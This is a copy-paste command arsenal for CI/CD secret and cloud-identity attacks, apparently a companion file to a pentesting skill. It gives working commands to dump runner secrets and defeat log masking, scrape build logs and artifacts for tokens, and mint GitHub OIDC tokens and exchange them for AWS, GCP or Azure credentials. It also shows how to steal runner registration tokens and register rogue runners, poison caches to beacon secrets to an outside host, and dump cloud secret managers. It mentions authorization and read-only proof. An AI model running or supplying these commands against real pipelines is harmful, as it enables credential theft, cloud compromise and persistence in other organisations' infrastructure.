# CI/CD Secrets & Cloud-Identity Arsenal — `godmode-cicd-secrets`

Exhaustive, copy-paste command set for authorized CI/CD secret and cloud-identity abuse. `SKILL.md` carries the methodology; this is the long tail. Prove with a read-only identity check (`sts get-caller-identity`) or a secret **fingerprint** — never touch data or create resources without sign-off.

Legend: `<org>`, `<repo>`, `<collab>`=OAST host, `<arn>`=role ARN, `<acct>` = fill in.

---

## 1. Harvest from the runner environment

```bash
env | sort                                              # secrets mapped to env + CI metadata
printenv | grep -iE 'TOKEN|SECRET|KEY|PASSWORD|AWS_|AZURE_|GCP_|OIDC|ACTIONS_|VAULT_'
cat "$GITHUB_ENV" "$GITHUB_OUTPUT" 2>/dev/null          # inter-step passing can leak
# GitHub Actions high-value vars:
#   GITHUB_TOKEN                          scoped repo token (per workflow permissions:)
#   ACTIONS_ID_TOKEN_REQUEST_URL/_TOKEN   OIDC token endpoint (cloud federation)
#   ACTIONS_RUNTIME_TOKEN                 undocumented artifact/cache API token (ArtiPACKED)
#   ACTIONS_RUNTIME_URL / ACTIONS_CACHE_URL
# Masking-bypass demo (authorized; transform defeats the literal matcher):
echo "${SECRET}" | base64 ; echo "${SECRET:0:4}...${SECRET: -4}" ; echo "${SECRET}" | rev
```

## 2. Static sources — history, repo, logs

```bash
trufflehog git file://. --results=verified              # verified live secrets in git history
trufflehog filesystem ./checkout --results=verified
gitleaks detect --source . -v
gato enumerate -r <org>/<repo>                           # workflow secrets & OIDC usage
# Historical build logs are a secret store (tj-actions lesson):
gh run list -R <org>/<repo> --limit 100 --json databaseId -q '.[].databaseId' | while read id; do
  gh run view "$id" -R <org>/<repo> --log 2>/dev/null; done \
  | grep -iE 'AKIA|ghp_|gho_|ghs_|xox[baprs]-|eyJ|-----BEGIN|AIza'
```

## 3. ArtiPACKED — artifact pull + runtime token

```bash
# List & download artifacts (public repos downloadable by anyone)
gh api repos/<org>/<repo>/actions/artifacts --paginate | jq -r '.artifacts[]|[.id,.name,.archive_download_url]|@tsv'
gh api repos/<org>/<repo>/actions/artifacts/<id>/zip > art.zip && mkdir art && unzip -q art.zip -d art
trufflehog filesystem ./art --results=verified          # .git, env dumps, tokens
find art -name '.git' -o -name '*.env' -o -name '*.pem'  # common leak shapes
# ACTIONS_RUNTIME_TOKEN present -> artifact-replace race within its validity window (critical)
```

## 4. OIDC → cloud credential exchange

```bash
# Mint an OIDC token for the target cloud audience (from a runner you control)
OIDC=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r .value)
echo "$OIDC" | cut -d. -f2 | base64 -d 2>/dev/null | jq   # claims the policy SHOULD pin: sub, aud, repository, ref, environment, job_workflow_ref

# AWS
aws sts assume-role-with-web-identity --role-arn <arn> --role-session-name godmode-poc \
  --web-identity-token "$OIDC" > creds.json
AWS_ACCESS_KEY_ID=$(jq -r .Credentials.AccessKeyId creds.json) \
AWS_SECRET_ACCESS_KEY=$(jq -r .Credentials.SecretAccessKey creds.json) \
AWS_SESSION_TOKEN=$(jq -r .Credentials.SessionToken creds.json) aws sts get-caller-identity   # STOP here

# GCP Workload Identity Federation
GCP_OIDC=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=//iam.googleapis.com/projects/<n>/locations/global/workloadIdentityPools/<pool>/providers/<prov>" | jq -r .value)
# exchange at sts.googleapis.com:token then impersonate the mapped SA; check the pool attribute condition

# Azure
AZ_OIDC=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=api://AzureADTokenExchange" | jq -r .value)
# use as client_assertion against login.microsoftonline.com; federated credential keyed by `subject`
```

Finding = the **trust policy**, not the token: report the role ARN / WIF pool / app registration and the missing/loose `sub` / attribute condition / subject.

## 5. Runner registration-token theft

```bash
# On a self-hosted runner host
cat /home/*/actions-runner/.runner /home/*/actions-runner/.credentials 2>/dev/null
# Mint a registration token. NOTE: the workflow GITHUB_TOKEN has NO 'administration' permission
# (that key does not exist for GITHUB_TOKEN), so this needs a PAT or GitHub App token with repo
# 'administration' (repo-admin). GITHUB_TOKEN alone cannot manage self-hosted runners.
gh api -X POST repos/<org>/<repo>/actions/runners/registration-token   # needs admin PAT/App, not GITHUB_TOKEN
gh api -X POST orgs/<org>/actions/runners/registration-token
# -> register a rogue runner to intercept jobs / persist. GitLab: runner registration/authentication token.
```

## 6. Cache poisoning for secret exfil

```bash
# A cache written by an untrusted branch + restored by a privileged job can carry an exfil step or a
# backdoored dependency that reads secrets at restore time and beacons to <collab> (authorized canary).
gh api repos/<org>/<repo>/actions/caches --paginate | jq '.actions_caches[]|{key,ref,size_in_bytes}'
# Goal here: make the PRIVILEGED job leak ITS secrets to your collaborator (pair w/ godmode-cicd-pipeline).
```

## 7. Vault / secret-manager misconfiguration

```bash
vault token lookup                                       # policies on the CI token
vault token capabilities <path>                          # what this token can read
vault kv list secret/                                    # enumerate (read only what's in scope)
# Common misconfigs: AppRole secret_id committed in repo; policy far broader than the job; GitHub/GitLab
#   -> Vault JWT auth role with loose bound_claims (same gap as OIDC). Check: vault read auth/jwt/role/<r>
# Cloud secret managers:
aws secretsmanager list-secrets; aws ssm get-parameters-by-path --path / --with-decryption
gcloud secrets list; az keyvault secret list --vault-name <v>
```

## 8. Evidence checklist

Per finding record: the exact secret **source** (env/log/artifact/cache/history) or the precise **trust-policy gap** (role ARN/WIF pool + claims present + missing `sub`/condition). Prove cloud access with `get-caller-identity` only; prove secret read with a hash prefix (`sha256sum|cut -c1-8`); demonstrate exfil with a benign OAST callback carrying a marker. Recommend rotation for anything a compromised runner could have seen.
